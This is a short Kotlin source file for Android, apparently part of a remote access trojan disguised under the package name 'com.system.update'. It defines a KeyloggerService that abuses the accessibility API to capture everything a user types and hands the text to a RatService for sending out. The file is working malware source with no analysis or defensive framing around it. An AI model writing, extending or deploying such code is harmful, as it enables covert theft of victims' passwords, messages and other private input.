package com.system.update

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent

class KeyloggerService : AccessibilityService() {
    override fun onAccessibilityEvent(e: AccessibilityEvent) {
        if (e.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            RatService.instance?.send("keylog", mapOf("text" to (e.text?.joinToString("") ?: "")))
        }
    }
    override fun onInterrupt() {}
}
